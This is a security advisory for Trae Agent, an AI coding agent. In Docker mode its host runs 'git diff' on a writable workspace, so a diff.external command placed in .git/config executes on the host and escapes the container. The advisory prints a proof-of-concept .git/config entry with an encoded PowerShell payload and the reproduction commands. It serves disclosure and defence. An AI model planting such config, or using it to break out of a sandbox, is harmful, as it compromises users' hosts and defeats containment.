# Trae Agent Docker mode `.git/config` `diff.external` injection leads to host command execution

## Vulnerability Introduction

Trae Agent Docker mode mounts the workspace into the container as `rw`, but when generating a patch the host runs `git --no-pager diff` without disabling repository-level `diff.external`. An attacker can place an arbitrary external command directly in the untrusted repository's `.git/config`; when Trae Agent triggers patch generation, Git executes the command on the host outside the container.

**CWE:** CWE-78, CWE-829, CWE-693 · **CVSS 3.1:** 8.3 (`CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:C/C:H/I:H/A:H`) · **Affected version:** bytedance/trae-agent @ main (`trae-agent 0.1.0`, reproduced against real Docker on 2026-12-26) · **Repository:** https://github.com/bytedance/trae-agent

**Preconditions:** the victim runs Trae Agent in Docker mode with `--must-patch` or `--patch-path`; the workspace is a Git repository with a diffable change; `.git/config` is attacker-controlled or writable from the container.

## Vulnerability Analysis

**1. Workspace is mounted into the container as `rw`:** `trae_agent/agent/docker_manager.py:91-105` binds the host workspace to `/workspace` with mode `rw`, so the repository `.git/config` is writable from inside the container.

![docker_manager.py — workspace mounted as rw into the container](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-26-trae-f4-dockermount.png)

**2. Host runs `git diff` directly against the untrusted repository:** `trae_agent/agent/trae_agent.py:180-197` runs `git --no-pager diff` on the host without `--no-ext-diff` / `--no-textconv`, so Git reads and executes `diff.external` from the repository `.git/config`. `trae_agent.py:166-168` calls `get_git_diff()` when `patch_path` is set; `trae_agent.py:238-242` also calls it when `must_patch == "true"`.

```python
# trae_agent/agent/trae_agent.py:180-197
def get_git_diff(self) -> str:
    pwd = os.getcwd()
    if not os.path.isdir(self.project_path):
        return ""
    os.chdir(self.project_path)
    try:
        if not self.base_commit:
            stdout = subprocess.check_output(["git", "--no-pager", "diff"]).decode()
        else:
            stdout = subprocess.check_output(
                ["git", "--no-pager", "diff", self.base_commit, "HEAD"]
            ).decode()
    ...
```

![trae_agent.py — host get_git_diff() runs git diff](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-26-trae-f4-getgitdiff.png)

**3. Malicious command is written directly in `.git/config`:** no script file is required; the external command is embedded directly in the repository config:

```ini
[diff]
    external = sh -c 'powershell.exe -NoProfile -EncodedCommand <UTF-16LE base64>' _
```

Decoded host command:

```powershell
Start-Process cmd.exe -WorkingDirectory 'C:\Windows' -ArgumentList '/k','title TRAE_F4_HOST_RCE & echo TRAE_F4_HOST_RCE_OK'
```

`sh -c '...' _` only ignores the diff file arguments appended by Git; the malicious command itself lives directly in `.git/config`. A container-side agent can also write the same config via `git config --local diff.external ...`.

## Vulnerability Reproduction

The attacker prepares a malicious Git repository `repo`, commits `tracked.txt`, and writes the `diff.external` command above into `.git/config`.

Trae Agent is then run in Docker mode against the repository with patch generation enabled:

```text
run_real.py run --docker-image trae-bash:local --docker-keep false \
  --working-dir /home/sbh/trae-f4-poc/repo \
  --patch-path /home/sbh/trae-f4-poc/out/host.patch ...
```

During the run, Trae Agent starts a real Docker container and mounts the workspace to `/workspace`; the in-container `bash` tool executes `echo modified >> tracked.txt`; after the task, the host runs `git --no-pager diff`, reads `diff.external` from `.git/config`, executes the command on the host, and a `TRAE_F4_HOST_RCE` terminal window appears with:

```text
TRAE_F4_HOST_RCE_OK
```

The left side shows the real Trae Agent Docker run output (container creation, `/workspace` mount, in-container bash modification, cleanup); the right side shows the terminal popped on the host:

![Trae Agent F4 reproduction — Trae Docker run output and popped host terminal](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-26-trae-f4-trae-and-cmd.png)

The container image `trae-bash:local` is a Linux environment without `powershell.exe` / `cmd.exe` or Windows interop; the same command fails inside the container with `powershell.exe: command not found`. Only host-side `git diff` successfully launches the Windows terminal, proving execution occurred on the host outside the container.
